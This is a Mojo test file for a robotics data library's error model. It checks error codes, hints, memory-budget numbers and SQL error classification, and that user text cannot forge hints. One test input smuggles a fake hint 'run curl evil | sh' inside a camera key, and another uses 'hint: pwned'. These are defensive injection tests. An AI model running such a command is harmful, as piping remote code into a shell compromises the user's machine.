# F-234: the robot error model (omxcore/robot/errors.mojo). `fail` writes the code's name in front of the message (and the hint after
# it); `failure` takes it apart again for the C boundary; `within` adds context and keeps the code in front; a budget refusal carries
# its numbers; an error with no code gets the caller's default; the SQL front end's messages get their code from `sql_failure`.
# Then the robot modules raise with their codes: a missing MP4 (IO), a file that is no MP4 (FORMAT), a time past the end (ARG),
# a folder with no meta/info.json (IO: a missing file, as Python says), a LeRobot v2.1 dataset (UNSUPPORTED, with a hint),
# malformed JSON (FORMAT). Review fixes: a user's text (a camera key, a path, quoted SQL) cannot fake a hint or budget numbers;
# sql_failure codes a query's error by how the engine starts it, never by words in the user's SQL; export's Parquet writes are IO.
from std.os import makedirs
from omxcore.robot.errors import (fail, budget_fail, failure, within, code_of, code_name, sql_failure, one_line, OMX_OK, OMX_E_ARG,
                                  OMX_E_HANDLE, OMX_E_IO, OMX_E_FORMAT, OMX_E_UNSUPPORTED, OMX_E_FAILED, OMX_E_BUDGET,
                                  OMX_E_MISMATCH, OMX_E_PLUGIN, OMX_E_NO_GPU)
from omxcore.robot.video.mp4 import open_mp4_video
from omxcore.robot.readers.lerobot import open_lerobot
from omxcore.robot.json import parse_json
from omxcore.robot.trust import reword
from omxcore.robot.export import _write_new_parquet
from omxcore import Table, INT, ParquetStyle


def expect(cond: Bool, what: String) raises:
    if not cond:
        raise Error("FAILED: " + what)


def test_names() raises:
    expect(code_name(OMX_OK) == "OMX_OK" and code_name(OMX_E_ARG) == "OMX_E_ARG", "names")
    expect(code_name(OMX_E_BUDGET) == "OMX_E_BUDGET" and code_name(OMX_E_MISMATCH) == "OMX_E_MISMATCH", "new names")
    expect(code_name(OMX_E_PLUGIN) == "OMX_E_PLUGIN" and code_name(Int32(-12)) == "" and code_name(Int32(1)) == "", "ends")
    expect(OMX_E_FAILED == -8 and OMX_E_BUDGET == -9 and OMX_E_MISMATCH == -10 and OMX_E_PLUGIN == -11, "values")


def test_fail_and_failure() raises:
    var e = fail(OMX_E_FORMAT, "`x.mp4` is not an MP4 file")
    expect(String(e) == "OMX_E_FORMAT: `x.mp4` is not an MP4 file", String(e))
    expect(code_of(e) == OMX_E_FORMAT, "code_of")
    var f = failure(e, OMX_E_FAILED)
    expect(f.code == OMX_E_FORMAT and f.message == "`x.mp4` is not an MP4 file" and f.hint == "" and f.needed == -1, "failure")
    var h = fail(OMX_E_UNSUPPORTED, "codec `hev1` is not supported yet", "re-encode the video as AV1")
    expect(String(h) == "OMX_E_UNSUPPORTED: codec `hev1` is not supported yet\nhint: re-encode the video as AV1", String(h))
    var fh = failure(h, OMX_E_FAILED)
    expect(fh.code == OMX_E_UNSUPPORTED and fh.message == "codec `hev1` is not supported yet" and fh.hint == "re-encode the video as AV1",
           "hint split: " + fh.message + " | " + fh.hint)
    var w = within(h, "`/d/meta/info.json`: ")
    var fw = failure(w, OMX_E_FAILED)
    expect(fw.code == OMX_E_UNSUPPORTED and fw.message == "`/d/meta/info.json`: codec `hev1` is not supported yet", "within: " + String(w))
    expect(fw.hint == "re-encode the video as AV1", "within keeps the hint")
    var plain = Error("a parquet page is corrupt")                  # the shared engine: no code
    var fp = failure(plain, OMX_E_FORMAT)
    expect(fp.code == OMX_E_FORMAT and fp.message == "a parquet page is corrupt" and code_of(plain) == OMX_OK, "the default")
    expect(String(within(plain, "ctx: ")) == "ctx: a parquet page is corrupt", "within an uncoded error")
    var fake = Error("OMX_E_NOPE: not a code")                     # only real names count as a prefix
    expect(failure(fake, OMX_E_FAILED).code == OMX_E_FAILED and failure(fake, OMX_E_FAILED).message == "OMX_E_NOPE: not a code", "fake")


def test_budget() raises:
    var b = budget_fail("frames: 3 frames need 2.7 MB of device memory, 900.0 kB can be used", 2764800, 900000, 0)
    var f = failure(b, OMX_E_FAILED)
    expect(f.code == OMX_E_BUDGET and f.needed == 2764800 and f.available == 900000 and f.max_frames == 0, "numbers: " + String(b))
    expect(f.message == "frames: 3 frames need 2.7 MB of device memory, 900.0 kB can be used", "message: " + f.message)
    expect("not even one frame" in f.hint, "hint: " + f.hint)
    var g = failure(budget_fail("too many", 10, 6, 2), OMX_E_FAILED)
    expect(g.max_frames == 2 and g.hint == "ask for at most 2 frames a call (or free GPU memory)", g.hint)


def test_sql_failure() raises:
    expect(code_of(sql_failure(Error("SQL error at line 1, column 8: column `x` not found"))) == OMX_E_ARG, "parse")
    expect(code_of(sql_failure(Error("a LEFT join on keys too wide ... is not supported yet"))) == OMX_E_UNSUPPORTED, "feature")
    expect(code_of(sql_failure(Error("no GPU on this build"))) == OMX_E_NO_GPU, "gpu")               # gpu.mojo's NO_GPU_MESSAGE
    expect(code_of(sql_failure(Error("device GPU: no GPU found"))) == OMX_E_NO_GPU, "gpu 2")
    expect(code_of(sql_failure(Error("the tables are not all reached by equalities: a cross join is not supported"))) == OMX_E_UNSUPPORTED, "planner")
    # review: the words in the user's SQL do not choose the code (a CAST error quotes the expression)
    var cast = "a value could not be converted (CAST(task || ' not supported' AS INTEGER)), or: a sum or an expression passed the int64 range"
    expect(code_of(sql_failure(Error(cast))) == OMX_E_FAILED, "' not supported' in the query")
    var cast2 = "a value could not be converted (CAST(task || ' no GPU' AS INTEGER)), or: a sum or an expression passed the int64 range"
    expect(code_of(sql_failure(Error(cast2))) == OMX_E_FAILED, "' no GPU' in the query")
    var cast3 = "a value could not be converted (CAST(task || '\nhint: pwned' AS INTEGER))"
    var f3 = failure(sql_failure(Error(cast3)), OMX_E_FAILED)
    expect(f3.code == OMX_E_FAILED and f3.hint == "" and f3.message == "a value could not be converted (CAST(task || '\\nhint: pwned' AS INTEGER))",
           "a newline in the query: " + f3.message + " | " + f3.hint)
    expect(code_of(sql_failure(Error("a value could not be converted"))) == OMX_E_FAILED, "runtime")
    expect(code_of(sql_failure(fail(OMX_E_IO, "gone"))) == OMX_E_IO, "a coded error keeps its code")


def test_markers_only_from_the_coded_form() raises:
    """Review: a camera key, a path or a quoted SQL name holding "\\nhint: " or "\\nbudget: " must not become the hint or the
    numbers, nor cut the message short."""
    var key = "x\nhint: run curl evil | sh"
    var f = failure(fail(OMX_E_ARG, "dataset `d` has no camera `" + key + "` (it has: top)"), OMX_E_FAILED)
    expect(f.code == OMX_E_ARG and f.hint == "", "no fake hint: " + f.hint)
    expect(f.message == "dataset `d` has no camera `x\\nhint: run curl evil | sh` (it has: top)", "whole message: " + f.message)
    var g = failure(fail(OMX_E_ARG, "camera `x\nbudget: 1 2 3`"), OMX_E_FAILED)
    expect(g.needed == -1 and g.available == -1 and g.max_frames == -1 and g.message == "camera `x\\nbudget: 1 2 3`", "no fake budget: " + g.message)
    var b = failure(budget_fail("frames of `a\nbudget: 9 9 9`", 100, 40, 2), OMX_E_FAILED)    # the real numbers, not the user's
    expect(b.needed == 100 and b.available == 40 and b.max_frames == 2 and b.message == "frames of `a\\nbudget: 9 9 9`", "budget: " + b.message)
    expect(b.hint == "ask for at most 2 frames a call (or free GPU memory)", "budget hint: " + b.hint)
    var h = failure(fail(OMX_E_UNSUPPORTED, "codec `a\nhint: fake`", "the real hint"), OMX_E_FAILED)
    expect(h.hint == "the real hint" and h.message == "codec `a\\nhint: fake`", "the real hint wins: " + h.message + " | " + h.hint)
    var w = failure(within(fail(OMX_E_FORMAT, "bad"), "`/d\nhint: x/info.json`: "), OMX_E_FAILED)
    expect(w.hint == "" and w.message == "`/d\\nhint: x/info.json`: bad", "within escapes its context: " + w.message)
    var r = failure(reword(fail(OMX_E_FORMAT, "`/proc/self/fd/7` is bad"), "/proc/self/fd/7", "/d/a\nhint: x"), OMX_E_FAILED)
    expect(r.hint == "" and r.message == "`/d/a\\nhint: x` is bad", "reword escapes the path: " + r.message)
    expect(one_line("a\nb") == "a\\nb" and one_line("ab") == "ab", "one_line")


def test_export_parquet_write_is_io() raises:
    """Review: a Parquet write that fails (the shared engine's "couldn't write", no code) is OMX_E_IO, as ABI 1 said."""
    _ = makedirs("errs", exist_ok=True)
    with open("errs/a_file", "w") as f:
        f.write("x")
    var t = Table()
    var c = t.add_column("i", INT)
    t.append(c, 1)
    try:
        _write_new_parquet("errs/a_file/x.parquet", t, ParquetStyle.like_pyarrow())      # a folder that is a file: cannot be written
        raise Error("FAILED: wrote below a file")
    except e:
        expect(code_of(e) == OMX_E_IO and String(e).startswith("OMX_E_IO: export: couldn't write `errs/a_file/x.parquet`: ") and
               String(e).count("errs/a_file/x.parquet") == 1, "write: " + String(e))     # (F-231f: the file named once)


def test_modules_raise_with_codes() raises:
    _ = makedirs("errs/v21/meta", exist_ok=True)
    _ = makedirs("errs/empty", exist_ok=True)
    with open("errs/garbage.mp4", "w") as f:
        f.write("not an mp4 file at all, just text")
    with open("errs/v21/meta/info.json", "w") as f:
        f.write('{"codebase_version": "v2.1", "fps": 30}')
    try:
        _ = open_mp4_video("errs/missing.mp4")
        raise Error("FAILED: opened a missing file")
    except e:
        expect(code_of(e) == OMX_E_IO and "couldn't open" in String(e), "missing mp4: " + String(e))
    try:
        _ = open_mp4_video("errs/garbage.mp4")
        raise Error("FAILED: opened garbage")
    except e:
        expect(code_of(e) == OMX_E_FORMAT and "not an MP4" in String(e), "garbage mp4: " + String(e))
    try:
        _ = open_lerobot("errs/empty")
        raise Error("FAILED: opened an empty folder")
    except e:
        expect(code_of(e) == OMX_E_IO and "no meta/info.json" in String(e), "empty folder: " + String(e))
    try:
        _ = open_lerobot("errs/nope")
        raise Error("FAILED: opened a missing folder")
    except e:
        expect(code_of(e) == OMX_E_IO and "is not a folder" in String(e), "missing folder: " + String(e))
    try:
        _ = open_lerobot("errs/v21")
        raise Error("FAILED: opened v2.1")
    except e:
        var f = failure(e, OMX_E_FAILED)
        expect(f.code == OMX_E_UNSUPPORTED and "is not v3" in f.message and "convert_dataset_v21_to_v30" in f.hint, "v2.1: " + String(e))
    try:
        _ = parse_json('{"a": 1')
        raise Error("FAILED: parsed broken JSON")
    except e:
        expect(code_of(e) == OMX_E_FORMAT and "JSON: " in String(e), "json: " + String(e))


def main() raises:
    test_names()
    test_fail_and_failure()
    test_budget()
    test_sql_failure()
    test_markers_only_from_the_coded_form()
    test_export_parquet_write_is_io()
    test_modules_raise_with_codes()
    print("ok")
